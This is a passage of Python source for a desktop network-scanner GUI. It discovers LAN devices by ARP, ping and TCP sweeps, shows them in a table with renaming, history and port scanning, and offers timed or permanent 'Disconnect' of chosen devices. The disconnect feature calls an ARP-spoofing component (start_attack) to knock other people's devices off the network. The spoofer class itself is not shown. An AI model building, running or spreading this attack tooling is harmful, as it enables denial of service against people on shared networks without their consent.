        self.autoscan_spin=ttk.Spinbox(r2,from_=1,to=60,textvariable=self.autoscan_interval,width=4,font=("Segoe UI",9))
        self.autoscan_spin.pack(side=tk.LEFT)
        tk.Label(r2,text="min",font=("Segoe UI",9),bg=th["bg2"],fg=th["fg2"]).pack(side=tk.LEFT,padx=2)

        # Right side buttons
        for txt,cmd,fg in [("🔧 Diag",self.run_diagnostics,th["yellow"]),("🌐 Router",self.open_router,th["fg"]),("📡 WiFi",self.scan_wifi,th["fg"])]:
            tk.Button(r2,text=txt,font=("Segoe UI",9),bg=th["bg3"],fg=fg,relief=tk.FLAT,command=cmd).pack(side=tk.RIGHT,padx=2)

        # ─ Stats bar ─
        stats=tk.Frame(self.root,bg=th["bg"]); stats.pack(fill=tk.X,padx=10,pady=4)
        self.stats={}
        for key,lbl,color in [("found","🟢 Devices Found",th["green"]),("blocked","⛔ Blocked",th["red"]),("new","🔔 New Devices",th["yellow"]),("method","📡 Last Scan",th["accent"])]:
            f=tk.Frame(stats,bg=th["bg2"],padx=25,pady=6); f.pack(side=tk.LEFT,fill=tk.X,expand=True,padx=3)
            tk.Label(f,text=lbl,font=("Segoe UI",8),bg=th["bg2"],fg=th["fg2"]).pack()
            self.stats[key]=tk.Label(f,text="-",font=("Consolas",17,"bold"),bg=th["bg2"],fg=color)
            self.stats[key].pack()

        # ─ Main area ─
        main=tk.Frame(self.root,bg=th["bg"]); main.pack(fill=tk.BOTH,expand=True,padx=10,pady=4)

        # Device list
        left=tk.Frame(main,bg=th["bg2"]); left.pack(side=tk.LEFT,fill=tk.BOTH,expand=True,padx=(0,5))
        hf=tk.Frame(left,bg=th["bg2"]); hf.pack(fill=tk.X,padx=10,pady=(8,2))
        tk.Label(hf,text="📱  DEVICES",font=("Segoe UI",12,"bold"),bg=th["bg2"],fg=th["accent"]).pack(side=tk.LEFT)
        tk.Label(hf,text="  ✏️ Double-click to rename  |  Right-click for options",font=("Segoe UI",8),bg=th["bg2"],fg=th["border"]).pack(side=tk.LEFT,padx=8)
        self.device_count_lbl=tk.Label(hf,text="",font=("Segoe UI",9),bg=th["bg2"],fg=th["fg2"]); self.device_count_lbl.pack(side=tk.RIGHT,padx=8)

        tf=tk.Frame(left,bg=th["bg2"]); tf.pack(fill=tk.BOTH,expand=True,padx=8,pady=(0,8))
        style=ttk.Style(); style.theme_use("clam")
        style.configure("D.Treeview",background=th["bg"],foreground=th["fg"],fieldbackground=th["bg"],font=("Consolas",10),rowheight=30)
        style.configure("D.Treeview.Heading",background=th["bg3"],foreground=th["accent"],font=("Segoe UI",10,"bold"))
        style.map("D.Treeview",background=[("selected",th["sel"])])

        # Columns: Status | Ping | Name | IP | MAC | Vendor | Hostname
        cols=("Status","Ping","Name","IP","MAC","Vendor","Group","Hostname")
        self.tree=ttk.Treeview(tf,columns=cols,show="headings",style="D.Treeview",selectmode="extended")
        ws={"Status":110,"Ping":65,"Name":130,"IP":118,"MAC":145,"Vendor":108,"Group":85,"Hostname":130}
        for col in cols:
            self.tree.heading(col,text=col,command=lambda c=col:self._sort(c))
            self.tree.column(col,width=ws.get(col,100))
        sb=ttk.Scrollbar(tf,orient=tk.VERTICAL,command=self.tree.yview)
        self.tree.configure(yscrollcommand=sb.set)
        self.tree.pack(side=tk.LEFT,fill=tk.BOTH,expand=True); sb.pack(side=tk.RIGHT,fill=tk.Y)

        for tag,bg in [('online',th["row_on"]),('blocked',th["row_off"]),('router',th["row_rt"]),('self',th["row_me"]),('new',th["bg3"])]:
            self.tree.tag_configure(tag,background=bg)

        self.tree.bind("<Double-1>",self._dblclick)
        self._sort_col="IP"; self._sort_rev=False

        # Context menu
        self.menu=tk.Menu(self.tree,tearoff=0,bg=th["bg2"],fg=th["fg"])
        self.menu.add_command(label="⛔ Disconnect (Timer)",    command=self.disconnect_selected)
        self.menu.add_command(label="⛔ Disconnect (Permanent)",command=self.disconnect_permanent)
        self.menu.add_command(label="✅ Reconnect",             command=self.reconnect_selected)
        self.menu.add_separator()
        self.menu.add_command(label="✏️ Rename Device",         command=self._rename_sel)
        self.menu.add_command(label="🗑 Clear Name",            command=self._clear_name)
        self.menu.add_separator()
        self.menu.add_command(label="📋 Copy IP",               command=self.copy_ip)
        self.menu.add_command(label="📋 Copy MAC",              command=self.copy_mac)
        self.menu.add_command(label="🌐 Open in Browser",       command=self.open_browser)
        self.menu.add_command(label="📸 Web Preview",              command=self.web_preview)
        self.menu.add_command(label="🔒 Port Scanner",             command=self.port_scan)
        self.menu.add_command(label="🧠 Assign Group",             command=self.assign_group)
        self.tree.bind("<Button-3>",lambda e:self.show_menu(e))

        # Log console
        right=tk.Frame(main,bg=th["bg2"],width=400); right.pack(side=tk.LEFT,fill=tk.BOTH,padx=(4,0)); right.pack_propagate(False)
        tk.Label(right,text="📋  LOG",font=("Segoe UI",11,"bold"),bg=th["bg2"],fg=th["accent"]).pack(pady=8)
        self.console=scrolledtext.ScrolledText(right,font=("Consolas",8),bg=th["bg"],fg=th["fg2"],relief=tk.FLAT)
        self.console.pack(fill=tk.BOTH,expand=True,padx=8,pady=(0,8))
        for tag,color in [("info",th["accent"]),("success",th["green"]),("warning",th["yellow"]),("error",th["red"]),("dim",th["border"])]:
            self.console.tag_configure(tag,foreground=color)

        # Notification bar (hidden by default)
        self.notif_frame=tk.Frame(self.root,bg=th["yellow"])
        self.notif_label=tk.Label(self.notif_frame,text="",font=("Segoe UI",10,"bold"),bg=th["yellow"],fg=th["bg"])
        self.notif_label.pack(side=tk.LEFT,padx=15,pady=5)
        tk.Button(self.notif_frame,text="✕",font=("Segoe UI",9),bg=th["yellow"],fg=th["bg"],relief=tk.FLAT,command=self._hide_notif).pack(side=tk.RIGHT,padx=10)

    # ── Notification ─────────────────────────────────────────
    def _notify(self, msg):
        self.notif_label.config(text=msg)
        self.notif_frame.pack(fill=tk.X,padx=10,pady=2,before=self.console.master.master)
        self.root.after(8000, self._hide_notif)

    def _hide_notif(self):
        self.notif_frame.pack_forget()

    # ── Auto-scan ────────────────────────────────────────────
    def _toggle_autoscan(self):
        if self.autoscan_var.get():
            self._run_autoscan()
            self.log(f"⏱ Auto-scan ON every {self.autoscan_interval.get()} min","success")
        else:
            if self._autoscan_job: self.root.after_cancel(self._autoscan_job); self._autoscan_job=None
            self.log("⏱ Auto-scan OFF","warning")

    def _run_autoscan(self):
        if self.autoscan_var.get() and not self.scanning:
            self.log("⏱ Auto-scan triggered","info")
            self.start_scan("all")
        if self.autoscan_var.get():
            mins=self.autoscan_interval.get()
            self._autoscan_job=self.root.after(mins*60000, self._run_autoscan)

    # ── Search/Filter ────────────────────────────────────────
    def _apply_filter(self):
        q=self.search_var.get().lower().strip()
        for item in self.tree.get_children():
            vals=self.tree.item(item)['values']
            # vals = Status|Ping|Name|IP|MAC|Vendor|Hostname
            text=f"{vals[2]} {vals[3]} {vals[4]} {vals[5]} {vals[6]}".lower()
            if q in text or not q:
                self.tree.reattach(item,"",tk.END)
            else:
                self.tree.detach(item)
        self._upd_device_count()

    # ── Column sort ──────────────────────────────────────────
    def _sort(self, col):
        if self._sort_col==col: self._sort_rev=not self._sort_rev
        else: self._sort_col=col; self._sort_rev=False
        items=[(self.tree.set(k,col),k) for k in self.tree.get_children("")]
        try: items.sort(key=lambda x:x[0],reverse=self._sort_rev)
        except: pass
        for i,(val,k) in enumerate(items): self.tree.move(k,"",i)

    # ── Logging (thread-safe) ─────────────────────────────────
    def _log_ui(self, msg, level="info"):
        ts = datetime.now().strftime("%H:%M:%S")
        self.console.insert(tk.END, f"[{ts}] ", "dim")
        self.console.insert(tk.END, f"{msg}\n", level)
        self.console.see(tk.END)

    def log(self, msg, level="info"):
        if threading.current_thread() is threading.main_thread():
            self._log_ui(msg, level)
        else:
            self.root.after(0, lambda m=msg, l=level: self._log_ui(m, l))

    def _set_method_stat(self, text):
        if threading.current_thread() is threading.main_thread():
            self.stats['method'].config(text=text)
        else:
            self.root.after(0, lambda t=text: self.stats['method'].config(text=t))

    def _sync_spoofer(self):
        if not (self.router_ip and self.router_mac):
            return
        if not self.spoofer:
            self.spoofer = ARPSpoofer(self.router_ip, self.router_mac, self.my_mac, self.active_iface)
        else:
            self.spoofer.gw_ip = self.router_ip
            self.spoofer.gw_mac = norm_mac(self.router_mac)
            if self.my_mac and self.my_mac != "00:00:00:00:00:00":
                self.spoofer.my_mac = norm_mac(self.my_mac)
            if self.active_iface:
                self.spoofer.iface = self.active_iface

    def _detect_network(self):
        self.router_ip = None; self.my_ip = None; self.network = None
        self.my_mac = None; self.active_iface = None

        # 1) netifaces (if installed)
        if NETIFACES_AVAILABLE:
            try:
                gws = netifaces.gateways()
                gw = gws.get('default', {}).get(netifaces.AF_INET)
                if gw:
                    self.router_ip = gw[0]; iface = gw[1]
                    addrs = netifaces.ifaddresses(iface)
                    if netifaces.AF_INET in addrs:
                        info = addrs[netifaces.AF_INET][0]
                        self.my_ip = info.get('addr'); mask = info.get('netmask')
                        if self.my_ip and mask:
                            self.network = str(ipaddress.IPv4Network(f"{self.my_ip}/{mask}", strict=False))
                    if netifaces.AF_LINK in addrs:
                        self.my_mac = norm_mac(addrs[netifaces.AF_LINK][0].get('addr', ''))
            except: pass

        # 2) Scapy routing table (works out-of-the-box on Windows/Linux/macOS)
        if SCAPY_AVAILABLE:
            try:
                iface, scapy_ip, scapy_gw = conf.route.route("0.0.0.0")
                if iface:
                    self.active_iface = iface
                    conf.iface = iface
                if not self.my_ip and scapy_ip and scapy_ip != "0.0.0.0":
                    self.my_ip = scapy_ip
                if not self.router_ip and scapy_gw and scapy_gw != "0.0.0.0":
                    self.router_ip = scapy_gw
                if not self.my_mac and self.active_iface:
                    m = get_if_hwaddr(self.active_iface)
                    if m and m != "00:00:00:00:00:00":
                        self.my_mac = norm_mac(m)
                if not self.network and self.my_ip:
                    # Find exact subnet mask from Scapy routes
                    for net, msk, gw, ifc, addr, _ in conf.route.routes:
                        if addr == self.my_ip and msk not in (0, 0xFFFFFFFF):
                            net_ip = ipaddress.IPv4Address(net)
                            msk_ip = ipaddress.IPv4Address(msk)
                            self.network = str(ipaddress.IPv4Network(f"{net_ip}/{msk_ip}", strict=False))
                            break
            except: pass

        # 3) OS fallback (Windows route print / ipconfig)
        if (not self.router_ip or not self.my_ip) and platform.system() == "Windows":
            try:
                r = subprocess.run(["route", "print", "0.0.0.0"], capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW, timeout=3)
                for line in r.stdout.splitlines():
                    m = re.search(r'0\.0\.0\.0\s+0\.0\.0\.0\s+(\d+\.\d+\.\d+\.\d+)\s+(\d+\.\d+\.\d+\.\d+)', line)
                    if m:
                        if not self.router_ip: self.router_ip = m.group(1)
                        if not self.my_ip: self.my_ip = m.group(2)
                        break
            except: pass

        # 4) Socket fallback for my_ip + /24 guess only as last resort
        if not self.my_ip:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            self.my_ip = s.getsockname()[0]; s.close()
        if not self.router_ip and self.my_ip:
            p = self.my_ip.split('.'); self.router_ip = '.'.join(p[:3]) + '.1'
        if not self.network and self.my_ip:
            p = self.my_ip.split('.'); self.network = '.'.join(p[:3]) + '.0/24'

    # ── Diagnostics ──────────────────────────────────────────
    def run_diagnostics(self):
        self.log("="*48,"info"); self.log("🔧 RUNNING DIAGNOSTICS","warning"); self.log("="*48,"info")
        self.log(f"✅ Admin: {'YES' if is_admin() else 'NO — Right-click → Run as Administrator'}","success" if is_admin() else "error")
        self.log(f"{'✅' if SCAPY_AVAILABLE else '❌'} Scapy: {'OK' if SCAPY_AVAILABLE else SCAPY_ERROR}","success" if SCAPY_AVAILABLE else "error")
        if platform.system()=="Windows":
            npcap=os.path.exists(r"C:\Windows\System32\Npcap") or os.path.exists(r"C:\Windows\System32\wpcap.dll")
            self.log(f"{'✅' if npcap else '❌'} Npcap: {'OK' if npcap else 'NOT INSTALLED → https://npcap.com/'}","success" if npcap else "error")
        self.log("","info"); self.log("🌐 DETECTING NETWORK...","info")
        try:
            self._detect_network()
            self.log(f"✅ Your IP: {self.my_ip}  (MAC: {self.my_mac or '?'})","success")
            self.log(f"✅ Router: {self.router_ip}","success")
            self.log(f"✅ Network: {self.network}","success")
            self.router_mac = self.get_mac(self.router_ip)
            if self.router_mac:
                self.log(f"✅ Router MAC: {self.router_mac}","success")
                self._sync_spoofer()
            else:
                self.log("⚠️ Router MAC not resolved yet (will retry on scan/disconnect)","warning")
            self.network_entry.delete(0,tk.END); self.network_entry.insert(0,self.network or "192.168.1.0/24")
            self.status_label.config(text=f"Router: {self.router_ip} ({self.router_mac or '?'}) | You: {self.my_ip}")
        except Exception as e:
            self.log(f"❌ {e}","error"); self.network_entry.insert(0,"192.168.1.0/24")
        self.log(f"✏️ Saved names: {len(self.device_names.names)}  |  History: {len(self.device_history.history)}","info")
        self.log("="*48,"info"); self.log("✅ Ready. Click SCAN.","success"); self.log("="*48,"info")

    # ── MAC helpers ──────────────────────────────────────────
    def get_mac(self, ip):
        if not ip: return None
        if SCAPY_AVAILABLE and is_admin():
            try:
                ans, _ = srp(
                    Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                    iface=self.active_iface or conf.iface,
                    timeout=1.5, retry=1, verbose=0
                )
                for _, r in ans:
                    if r.hwsrc: return norm_mac(r.hwsrc)
            except: pass
            try:
                m = getmacbyip(ip)
                if m and m != "ff:ff:ff:ff:ff:ff": return norm_mac(m)
            except: pass
        # Check OS ARP cache, and if missing, ping once to populate ARP cache
        m = self._mac_cache(ip)
        if m: return m
        self.ping_ms(ip)
        return self._mac_cache(ip)

    def _mac_cache(self,ip):
        try:
            if platform.system()=="Windows":
                r=subprocess.run(["arp","-a",ip],capture_output=True,text=True,creationflags=subprocess.CREATE_NO_WINDOW)
                m=re.search(r'([0-9a-fA-F]{2}[:-]){5}[0-9a-fA-F]{2}',r.stdout)
                if m: return m.group(0).replace('-',':').upper()
            else:
                r=subprocess.run(["arp","-n",ip],capture_output=True,text=True)
                m=re.search(r'([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}',r.stdout)
                if m: return m.group(0).upper()
        except: pass
        return None

    def get_arp_cache(self):
        devs=[]
        try:
            if platform.system()=="Windows":
                r=subprocess.run(["arp","-a"],capture_output=True,text=True,creationflags=subprocess.CREATE_NO_WINDOW)
                for line in r.stdout.split('\n'):
                    m=re.search(r'(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{17})\s+(\w+)',line)
                    if m:
                        ip=m.group(1); mac=m.group(2).replace('-',':').upper()
                        if mac!="FF:FF:FF:FF:FF:FF" and not ip.endswith('.255'): devs.append({'ip':ip,'mac':mac})
            else:
                r=subprocess.run(["arp","-n"],capture_output=True,text=True)
                for line in r.stdout.split('\n'):
                    m=re.search(r'(\d+\.\d+\.\d+\.\d+)\s+\w+\s+([0-9a-fA-F:]{17})',line)
                    if m:
                        ip=m.group(1); mac=m.group(2).upper()
                        if mac!="FF:FF:FF:FF:FF:FF": devs.append({'ip':ip,'mac':mac})
        except Exception as e: self.log(f"ARP cache: {e}","warning")
        return devs

    def get_vendor(self,mac): return OUI_DB.get((mac or "").upper().replace('-',':')[:8],"Unknown") if mac and mac!="-" else "Unknown"

    # ── Ping with ms ─────────────────────────────────────────
    def ping_ms(self,ip):
        try:
            t0=time.time()
            if platform.system()=="Windows":
                r=subprocess.run(["ping","-n","1","-w","800",ip],capture_output=True,creationflags=subprocess.CREATE_NO_WINDOW,timeout=2)
                if r.returncode==0:
                    m=re.search(r'[Tt]ime[=<](\d+)',r.stdout.decode('utf-8','ignore'))
                    return int(m.group(1)) if m else int((time.time()-t0)*1000)
            else:
                r=subprocess.run(["ping","-c","1","-W","1",ip],capture_output=True,timeout=2)
                if r.returncode==0:
                    m=re.search(r'time[=<]([\d.]+)',r.stdout.decode('utf-8','ignore'))
                    return int(float(m.group(1))) if m else int((time.time()-t0)*1000)
        except: pass
        return None

    # ── Scan ─────────────────────────────────────────────────
    def start_full_scan(self):
        if not self.scanning: self.start_scan("all")

    def start_scan(self,method="all"):
        if self.scanning: return
        network=self.network_entry.get().strip()
        if not network: messagebox.showerror("Error","Enter network!"); return
        self.scanning=True
        self.scan_btn.config(state=tk.DISABLED,text="⏳ Scanning...")
        for item in self.tree.get_children(): self.tree.delete(item)
        self.devices.clear()
        self.log("="*48,"info"); self.log(f"🔍 SCAN: {network}  [{method.upper()}]","success"); self.log("="*48,"info")
        threading.Thread(target=self._scan_thread,args=(network,method),daemon=True).start()

    def _scan_thread(self,network,method):
        all_d={}; new_macs=[]; t_start=time.time()
        try:
            net_obj = ipaddress.IPv4Network(network, strict=False)
            net_hosts = [str(ip) for ip in net_obj.hosts()]

            # 1) ARP Scan first (fastest & most reliable L2 discovery)
            if method in ["all","arp"] and SCAPY_AVAILABLE and is_admin():
                self._set_method_stat("ARP"); self.log("⚡ ARP SCAN...","info")
                for d in self._arp_scan(network):
                    all_d[d['ip']] = d

            # 2) Ping sweep (skip already-found IPs in 'all' mode)
            if method in ["all","ping"]:
                targets = [ip for ip in net_hosts if ip not in all_d] if method=="all" else net_hosts
                if targets:
                    self._set_method_stat("Ping"); self.log(f"📡 PING SWEEP ({len(targets)} hosts)...","info")
                    pd = self._ping_sweep(targets)
                    self.log(f"✅ Ping: +{len(pd)}","success")
                    for d in pd:
                        if d['ip'] not in all_d: all_d[d['ip']] = d

            # 3) OS ARP Cache (single fast read, also fills missing MACs)
            if method in ["all","cache","ping"]:
                self._set_method_stat("Cache"); self.log("📋 ARP CACHE...","info")
                for d in self.get_arp_cache():
                    ip = d['ip']
                    try:
                        if ipaddress.IPv4Address(ip) not in net_obj: continue
                    except: continue
                    if ip not in all_d: all_d[ip] = d
                    elif not all_d[ip].get('mac') or all_d[ip]['mac']=='-': all_d[ip]['mac'] = d['mac']

            # 4) TCP scan (skip already-found IPs in 'all' mode)
            if method in ["all","tcp"]:
                targets = [ip for ip in net_hosts if ip not in all_d] if method=="all" else net_hosts
                if targets:
                    self._set_method_stat("TCP"); self.log(f"🔌 TCP SCAN ({len(targets)} hosts)...","info")
                    for d in self._tcp_scan(targets):
                        if d['ip'] not in all_d: all_d[d['ip']] = d

            # Ensure own IP & MAC are present
            if self.my_ip and self.my_ip not in all_d and self.my_mac:
                all_d[self.my_ip] = {'ip': self.my_ip, 'mac': self.my_mac, 'ping_ms': 0}

            # Sync router MAC if found (or resolve explicitly if still missing)
            if self.router_ip in all_d and all_d[self.router_ip].get('mac') not in (None, '-', ''):
                self.router_mac = norm_mac(all_d[self.router_ip]['mac'])
                self._sync_spoofer()
            elif self.router_ip and not self.router_mac:
                rm = self.get_mac(self.router_ip)
                if rm:
                    self.router_mac = rm
                    self._sync_spoofer()

            # 5) Parallel Hostname + Ping RTT resolution
            self._set_method_stat("Resolve"); self.log(f"🔍 RESOLVING {len(all_d)} devices...","info")
            def _resolve(item):
                ip, dev = item
                dev['mac'] = norm_mac(dev.get('mac', '-'))
                try: dev['hostname'] = socket.gethostbyaddr(ip)[0]
                except: dev['hostname'] = "-"
                dev['vendor'] = self.get_vendor(dev['mac'])
                dev['custom_name'] = self.device_names.get(dev['mac'])
                if dev.get('ping_ms') is None:
                    dev['ping_ms'] = self.ping_ms(ip)
                return ip, dev

            with concurrent.futures.ThreadPoolExecutor(max_workers=64) as ex:
                for ip, dev in ex.map(_resolve, list(all_d.items())):
                    mac = dev.get('mac', '-')
                    self.device_history.seen(mac, ip, dev['vendor'])
                    if mac not in self.known_macs and mac != "-":
                        new_macs.append(dev)
                        self.known_macs.add(mac)
                    self.devices[ip] = dev
                    self.root.after(0, lambda d=dev: self._add_row(d))

            self._set_method_stat(f"Done ({time.time()-t_start:.1f}s)")

        except Exception as e:
            self.log(f"❌ {e}","error")
            import traceback; self.log(traceback.format_exc(),"error")
        finally:
            self.scanning=False
            self.root.after(0,lambda:self.scan_btn.config(state=tk.NORMAL,text="🔍 SCAN ALL"))
            self.root.after(0,self._update_stats)
            self.root.after(0,self._upd_device_count)
            self.log(f"✅ DONE: {len(all_d)} devices in {time.time()-t_start:.1f}s","success")
            if new_macs:
                names=[self.device_names.get(d.get('mac','')) or d.get('vendor') or d['ip'] for d in new_macs]
                self.root.after(0,lambda:self._notify(f"🔔 {len(new_macs)} new device(s): {', '.join(names[:3])}"))
                self.root.after(0,lambda n=len(new_macs):self.stats['new'].config(text=str(n)))

    def _ping_sweep(self, hosts):
        devs=[]
        try:
            def ping(ip_s):
                try:
                    t0 = time.time()
                    if platform.system()=="Windows":
                        r=subprocess.run(["ping","-n","1","-w","250",ip_s],capture_output=True,creationflags=subprocess.CREATE_NO_WINDOW,timeout=1.5)
                        if r.returncode==0:
                            m=re.search(r'[Tt]ime[=<](\d+)',r.stdout.decode('utf-8','ignore'))
                            ms=int(m.group(1)) if m else int((time.time()-t0)*1000)
                            return {'ip':ip_s,'mac':'-','ping_ms':ms}
                    else:
                        r=subprocess.run(["ping","-c","1","-W","1",ip_s],capture_output=True,timeout=1.5)
                        if r.returncode==0:
                            m=re.search(r'time[=<]([\d.]+)',r.stdout.decode('utf-8','ignore'))
                            ms=int(float(m.group(1))) if m else int((time.time()-t0)*1000)
                            return {'ip':ip_s,'mac':'-','ping_ms':ms}
                except: pass
                return None
            with concurrent.futures.ThreadPoolExecutor(max_workers=150) as ex:
                for res in ex.map(ping, hosts):
                    if res: devs.append(res)
        except Exception as e: self.log(f"Ping: {e}","error")
        return devs

    def _arp_scan(self,network):
        devs=[]
        try:
            pkt=Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=network); found={}
            iface = self.active_iface or conf.iface
            for _ in range(2):
                ans,_=srp(pkt,iface=iface,timeout=1.2,verbose=0,retry=1)
                for s,r in ans:
                    if r.psrc not in found:
                        ms = max(1, int((r.time - s.sent_time) * 1000)) if hasattr(s, 'sent_time') and hasattr(r, 'time') else None
                        found[r.psrc]={'ip':r.psrc,'mac':norm_mac(r.hwsrc),'ping_ms':ms}
                        self.log(f"   ARP: {r.psrc} ({norm_mac(r.hwsrc)})","success")
                time.sleep(0.15)
            devs=list(found.values())
        except PermissionError: self.log("   Need admin!","error")
        except Exception as e: self.log(f"   ARP: {e}","error")
        return devs

    def _tcp_scan(self, hosts):
        devs=[]; ports=[80,443,445,22,8080]
        try:
            def chk(ip_s):
                for p in ports:
                    try:
                        s=socket.socket(); s.settimeout(0.15)
                        if s.connect_ex((ip_s,p))==0: s.close(); return {'ip':ip_s,'mac':'-'}
                        s.close()
                    except: pass
                return None
            with concurrent.futures.ThreadPoolExecutor(max_workers=180) as ex:
                for r in ex.map(chk, hosts):
                    if r: devs.append(r); self.log(f"   TCP: {r['ip']}","success")
        except Exception as e: self.log(f"TCP: {e}","error")
        return devs

    # ── Tree row ─────────────────────────────────────────────
    def _add_row(self,dev):
        ip=dev['ip']; is_atk=self.spoofer and self.spoofer.is_atk(ip)
        if ip==self.router_ip: status,tag="🔷 ROUTER","router"
        elif ip==self.my_ip:   status,tag="🟣 YOU","self"
        elif is_atk:
            eta=self.spoofer.eta(ip) if self.spoofer else None
            status=f"⛔ {int(eta//3600)}h{int((eta%3600)//60):02d}m" if eta else "⛔ BLOCKED"
            tag="blocked"
        else: status,tag="🟢 ONLINE","online"
        ms=dev.get('ping_ms'); ping_str=f"{ms}ms" if ms is not None else "-"
        name=dev.get('custom_name','') or self.device_names.get(dev.get('mac',''))
        # Mark new devices
        mac=dev.get('mac','-')
        if mac in self.device_history.history and self.device_history.history.get(mac.upper(),{}).get('count',1)==1:
            pass  # already tagged as new via known_macs
        group = self.group_mgr.get(mac)
        self.tree.insert("",tk.END,values=(status,ping_str,name,ip,mac,dev.get('vendor','Unknown'),group,dev.get('hostname','-')),tags=(tag,))

    def _upd_device_count(self):
        vis=len(self.tree.get_children())
        self.device_count_lbl.config(text=f"Showing {vis} / {len(self.devices)} devices")

    def _update_stats(self):
        self.stats['found'].config(text=str(len(self.devices)))
        blocked=sum(1 for t in (self.spoofer.targets.values() if self.spoofer else []) if t.get('active'))
        self.stats['blocked'].config(text=str(blocked))
        self._upd_device_count()

    # ── Export CSV ───────────────────────────────────────────
    def export_csv(self):
        from tkinter import filedialog
        fn=filedialog.asksaveasfilename(defaultextension=".csv",filetypes=[("CSV","*.csv"),("All","*.*")],title="Export Devices")
        if not fn: return
        try:
            with open(fn,'w',newline='',encoding='utf-8') as f:
                w=csv.writer(f)
                w.writerow(["Status","Ping","Name","IP","MAC","Vendor","Hostname","First Seen","Last Seen"])
                for item in self.tree.get_children():
                    v=self.tree.item(item)['values']
                    mac=(v[4] or "").upper()
                    h=self.device_history.get(mac)
                    w.writerow([*v,h.get('first_seen','-'),h.get('last_seen','-')])
            self.log(f"📤 Exported: {fn}","success")
            messagebox.showinfo("Exported",f"Saved to:\n{fn}")
        except Exception as e: messagebox.showerror("Error",str(e))

    # ── Network Map ──────────────────────────────────────────
    def show_map(self):
        if not self.devices: messagebox.showinfo("Map","Run a scan first!"); return
        NetworkMapWindow(self.root,self.devices,self.router_ip,self.my_ip,self.device_names,self.th)

    # ── History window ───────────────────────────────────────
    def show_history(self):
        HistoryWindow(self.root,self.device_history,self.device_names,self.th)

    # ── Rename ───────────────────────────────────────────────
    def _dblclick(self,event):
        item=self.tree.identify_row(event.y)
        if item: self._rename_item(item)

    def _rename_sel(self):
        s=self.tree.selection()
        if s: self._rename_item(s[0])
        else: messagebox.showwarning("","Select a device!")

    def _rename_item(self,item):
        v=self.tree.item(item)['values']; ip,mac=v[3],v[4]
        dlg=RenameDialog(self.root,ip,mac,self.device_names.get(mac),self.th)
        self.root.wait_window(dlg)
        if dlg.result is not None:
            self.device_names.set(mac,dlg.result)
            vals=list(v); vals[2]=dlg.result or ""
            self.tree.item(item,values=vals)
            self.log(f"✏️ {ip} → '{dlg.result or '(cleared)'}'","success")

    def _clear_name(self):
        s=self.tree.selection()
        if not s: return
        v=self.tree.item(s[0])['values']; self.device_names.delete(v[4])
        vals=list(v); vals[2]=""
        self.tree.item(s[0],values=vals); self.log(f"🗑 Name cleared for {v[3]}","info")

    # ── Disconnect ───────────────────────────────────────────
    def _chk_prereq(self):
        if not SCAPY_AVAILABLE: messagebox.showerror("Error","pip install scapy"); return False
        if not is_admin(): messagebox.showerror("Error","Run as Administrator!"); return False
        if not self.router_ip:
            self._detect_network()
        if not self.router_mac and self.router_ip:
            self.router_mac = self.get_mac(self.router_ip)
        if not self.router_mac:
            messagebox.showerror("Error", f"Could not detect router MAC for {self.router_ip or '?'}.\nEnsure you are connected to the network and run as Administrator.")
            return False
        self._sync_spoofer()
        return True

    def _valid_targets(self):
        sel=self.tree.selection()
        if not sel: messagebox.showwarning("","Select device(s)!"); return []
        out=[]
        for item in sel:
            v=list(self.tree.item(item)['values']); ip,mac=v[3],v[4]
            if ip==self.router_ip: self.log("⚠️ Cannot block router!","warning"); continue
            if ip==self.my_ip: self.log("⚠️ Cannot block yourself!","warning"); continue
            if not mac or mac=="-":
                resolved = self.get_mac(ip)
                if resolved:
                    mac = resolved
                    v[4] = mac
                    self.tree.item(item, values=v)
                    if ip in self.devices: self.devices[ip]['mac'] = mac
                else:
                    self.log(f"⚠️ Unknown MAC: {ip}","warning"); continue
            out.append((item,ip,norm_mac(mac)))
        return out

    def _on_spoof_error(self, ip, err):
        def _ui():
            self._set_status(ip, "🟢 ONLINE", "online")
            self._update_stats()
            self.log(f"❌ Disconnect failed for {ip}: {err}", "error")
        self.root.after(0, _ui)

    def disconnect_selected(self):
        if not self._chk_prereq(): return
        tgts=self._valid_targets()
        if not tgts: return
        ip0,mac0=tgts[0][1],tgts[0][2]
        dlg=TimedDisconnectDialog(self.root,self.device_names.get(mac0) or ip0,self.th)
        self.root.wait_window(dlg)
        if dlg.result_hours is None: return
        h=dlg.result_hours
        for item,ip,mac in tgts:
            def _cb(ti,pk): self.log(f"   {ti}: {pk} pkts sent","dim")
            def _rcb(ti): self.root.after(0,lambda t=ti:self._reconnected(t))
            if self.spoofer.start_attack(ip,mac,_cb,hours=h,rcb=_rcb,err_cb=self._on_spoof_error):
                self._set_status(ip,f"⛔ {h}h00m","blocked")
                self.log(f"⛔ {ip} ({mac}) blocked for {h}h | Auto-reconnect in {h}h","error")
        self._update_stats()

    def disconnect_permanent(self):
        if not self._chk_prereq(): return
        for item,ip,mac in self._valid_targets():
            def _cb(ti,pk): self.log(f"   {ti}: {pk} pkts sent","dim")
            if self.spoofer.start_attack(ip,mac,_cb,err_cb=self._on_spoof_error):
                self._set_status(ip,"⛔ BLOCKED","blocked")
                self.log(f"⛔ {ip} ({mac}) permanently blocked","error")
        self._update_stats()

    def _reconnected(self,ip):
        name=next((list(self.tree.item(i)['values'])[2] for i in self.tree.get_children() if self.tree.item(i)['values'][3]==ip),ip)
        self.log(f"✅ AUTO-RECONNECT: {name or ip}","success")
        self._set_status(ip,"🟢 ONLINE","online"); self._update_stats()

    def reconnect_selected(self):
        s=self.tree.selection()
        if not s: messagebox.showwarning("","Select device(s)!"); return
        if not self.spoofer: return
        for item in s:
            ip=self.tree.item(item)['values'][3]
            if self.spoofer.is_atk(ip):
                self.spoofer.stop(ip); self._set_status(ip,"🟢 ONLINE","online")
                self.log(f"✅ Reconnected: {ip}","success")
        self._update_stats()

    def reconnect_all(self):
        if not self.spoofer: return
        for ip in list(self.spoofer.targets): self.spoofer.stop(ip); self._set_status(ip,"🟢 ONLINE","online")
        self._update_stats(); self.log("✅ All reconnected!","success")

    def _set_status(self,ip,status,tag):
        for item in self.tree.get_children():
            if self.tree.item(item)['values'][3]==ip:
                v=list(self.tree.item(item)['values']); v[0]=status
                self.tree.item(item,values=v,tags=(tag,)); break

    # ── Misc ─────────────────────────────────────────────────
